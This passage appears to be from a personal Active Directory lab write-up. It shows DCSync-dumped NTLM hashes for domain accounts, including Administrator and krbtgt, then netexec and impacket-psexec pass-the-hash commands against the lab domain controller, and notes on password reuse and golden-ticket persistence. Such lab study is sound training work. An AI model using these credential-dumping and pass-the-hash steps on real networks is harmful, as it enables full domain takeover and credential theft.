[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c0ced2de918b4a7c1b9f4efd225dd503:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:ed660ebfc126870540fac805e6bf60b4:::
j.powell:1103:aad3b435b51404eeaad3b435b51404ee:ece7867aa78eec3b39a624fe2623eb71:::
svc.mssql:1104:aad3b435b51404eeaad3b435b51404ee:a2d7c7648421daa73315cd6f3fbdf2ab:::
svc.datasync:1105:aad3b435b51404eeaad3b435b51404ee:6cc2d44a5a8123200b9de6746a2d13f9:::
d.mercer:1106:aad3b435b51404eeaad3b435b51404ee:daa8b4f212bc7a8cd31a37a31dc9b659:::
svc.adsync:1107:aad3b435b51404eeaad3b435b51404ee:68ef4e1bae4570eb7565c75b9648b978:::
m.flores:1108:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
k.obrien:1109:aad3b435b51404eeaad3b435b51404ee:b56d2b5edf53f7e877584a4de4fd7f61:::
r.chen:1110:aad3b435b51404eeaad3b435b51404ee:b56d2b5edf53f7e877584a4de4fd7f61:::
t.walsh:1111:aad3b435b51404eeaad3b435b51404ee:b56d2b5edf53f7e877584a4de4fd7f61:::
h.gupta:1112:aad3b435b51404eeaad3b435b51404ee:b56d2b5edf53f7e877584a4de4fd7f61:::
...
...
```

We test if the hash works.
```
┌──(kali㉿kali)-[~/ADchain/15]
└─$ netexec smb 10.0.2.9 -u administrator -H c0ced2de918b4a7c1b9f4efd225dd503
SMB         10.0.2.9        445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hackerblueprint.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                          
SMB         10.0.2.9        445    DC01             [+] hackerblueprint.local\administrator:c0ced2de918b4a7c1b9f4efd225dd503 (Pwn3d!)
```

Pass the hash with impacket-psexec.
```
impacket-psexec -hashes :c0ced2de918b4a7c1b9f4efd225dd503 hackerblueprint.local/administrator@10.0.2.9
```

Notes:
#### The two "Administrators" are not the same account

- **First dump (10.0.2.128, local SAM):** that's the **local Administrator** of _that one machine_ — `RID 500` in the box's own SAM. It only has power on 10.0.2.128 (and any other box reusing the same local password). It is **not** domain admin.
- **Second dump (10.0.2.9 = the DC, NTDS via DCSync):** that's the **domain Administrator** — `RID 500` in the domain database. This one controls the **entire domain**.

Same name, same RID 500, completely different scope. "Administrator" exists _both_ locally on every machine _and_ in the domain. A local admin hash authenticates to that local account; it doesn't make you domain admin. That's why the second dump wasn't redundant — it's a different, far more powerful account.

#### The thing you noticed is a real finding

Look closely — both hashes are `c0ced2de918b4a7c1b9f4efd225dd503`. **Identical.** That means the local admin password on that member box is the _same_ as the domain admin password (classic password reuse). So in this lab, the local admin hash from dump 1 would in fact pass-the-hash straight to the DC as domain admin.

**But you couldn't have known that from dump 1 alone.** All dump 1 told you was "local admin of .128." You'd only discover it also works domain-wide by either testing it (PtH that hash against the DC) or dumping the domain — which is exactly what you just did. So enumerating further is how you _confirmed_ the win, not wasted effort.

#### Why the domain dump is the real prize

Two things in that second dump that a local SAM dump can **never** give you:

- **The domain Administrator hash** → control of every machine in the domain, not just one box.
- **`krbtgt:502:...:ed660ebfc126870540fac805e6bf60b4`** → the KDC master key. That's **golden-ticket** territory — forge a TGT for anyone, anytime. Ultimate domain persistence. You cannot get krbtgt from any local SAM, only from NTDS on the DC.